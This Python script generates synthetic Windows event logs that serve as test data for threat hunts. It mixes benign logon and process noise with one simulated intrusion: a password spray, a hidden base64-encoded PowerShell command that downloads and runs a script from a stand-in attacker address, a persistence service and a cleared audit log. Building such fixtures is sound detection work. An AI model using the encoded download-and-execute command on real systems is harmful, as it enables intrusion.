"""Write samples/windows.json: invented Windows events for the hunts in hunt/.

    python samples/make_windows_events.py samples/windows.json

Nothing here was recorded on a real machine. The addresses are documentation
ranges (RFC 5737), the names are made up, and the encoded commands are text the
hunt decodes and never runs. One host is attacked, one administrator uses an
encoded command for a good reason, and the rest is the noise a hunt has to stay
quiet about.
"""

from __future__ import annotations

import base64
import json
import sys
from datetime import datetime, timedelta

START = datetime(2026, 6, 13, 1, 0, 0)
ATTACKER = "203.0.113.50"
SYSMON = "Microsoft-Windows-Sysmon/Operational"


def encoded(command: str) -> str:
    """What PowerShell expects after -EncodedCommand: base64 of UTF-16LE."""
    return base64.b64encode(command.encode("utf-16-le")).decode("ascii")


def event(minutes: float, computer: str, log: str, event_id: int, **data: str) -> dict:
    when = START + timedelta(minutes=minutes)
    return {"TimeCreated": when.strftime("%Y-%m-%dT%H:%M:%S.%fZ"), "Computer": computer,
            "Log": log, "Id": event_id, "Data": data}


def logon(minutes: float, computer: str, user: str, ip: str, ok: bool, logon_type: str = "3") -> dict:
    return event(minutes, computer, "Security", 4624 if ok else 4625,
                 TargetUserName=user, IpAddress=ip, LogonType=logon_type)


def process(minutes: float, computer: str, command: str, parent: str) -> dict:
    return event(minutes, computer, "Security", 4688, CommandLine=command, ParentProcessName=parent)


def task(minutes: float, computer: str, name: str, command: str, arguments: str) -> dict:
    content = (f"<Task><Actions><Exec><Command>{command}</Command>"
               f"<Arguments>{arguments}</Arguments></Exec></Actions></Task>")
    return event(minutes, computer, "Security", 4698, TaskName=name, TaskContent=content)


def build() -> list[dict]:
    web, desk, files = "WEB-01.corp.example", "WS-14.corp.example", "FS-02.corp.example"
    explorer = r"C:\Windows\explorer.exe"
    events = []

    # Noise: people logging on, one of them mistyping, and a service account
    # whose password expired and that retries every quarter of an hour.
    for i in range(60):
        events.append(logon(i * 4, files, f"user{i % 12:02d}", f"10.0.0.{20 + i % 12}", ok=True))
    for i in range(3):
        events.append(logon(31 + i * 0.2, files, "user03", "10.0.0.23", ok=False))
    events.append(logon(32, files, "user03", "10.0.0.23", ok=True))
    for i in range(16):
        events.append(logon(i * 15, files, "svc-print", "10.0.0.9", ok=False))

    # Noise: ordinary processes, a signed service, a vendor's update task.
    for i in range(20):
        events.append(process(5 + i * 9, desk, r'"C:\Windows\System32\notepad.exe" notes.txt', explorer))
    events.append(event(12, desk, "System", 7045, ServiceName="ExampleAgent",
                        ImagePath=r'"C:\Program Files\Example\agent.exe" --service'))
    events.append(task(14, desk, r"\Example\Update", r"C:\Program Files\Example\update.exe", "/silent"))

    # An administrator's tool wraps an inventory command in base64.
    events.append(process(50, desk, "powershell.exe -NoProfile -EncodedCommand " + encoded(
        "Get-Service | Where-Object Status -eq 'Running'"), r"C:\Program Files\Example\agent.exe"))

    # The attack: a spray, one password that works, a download, a service that
    # survives a reboot, and the audit log cleared.
    for i in range(12):
        events.append(logon(70 + i * 0.25, web, f"user{i:02d}", ATTACKER, ok=False))
    events.append(logon(74, web, "user07", ATTACKER, ok=True))
    download = encoded(f"Invoke-RestMethod http://{ATTACKER}/stage.txt | Invoke-Expression")
    command = "powershell.exe -nop -w hidden -enc " + download
    events.append(process(77, web, command, r"C:\Windows\System32\wsmprovhost.exe"))
    events.append(event(77.01, web, SYSMON, 1, CommandLine=command,
                        ParentImage=r"C:\Windows\System32\wsmprovhost.exe"))
    events.append(event(81, web, "System", 7045, ServiceName="WinUpdateHelper",
                        ImagePath=r"C:\Users\Public\helper.exe -k"))
    events.append(event(88, web, "Security", 1102, SubjectUserName="user07"))

    return sorted(events, key=lambda e: e["TimeCreated"])


def render() -> str:
    """One event per line, so a change to the sample reads well in a diff."""
    return "[\n" + ",\n".join("  " + json.dumps(e) for e in build()) + "\n]\n"


if __name__ == "__main__":
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    with open(sys.argv[1], "w", encoding="utf-8", newline="\n") as f:
        f.write(render())
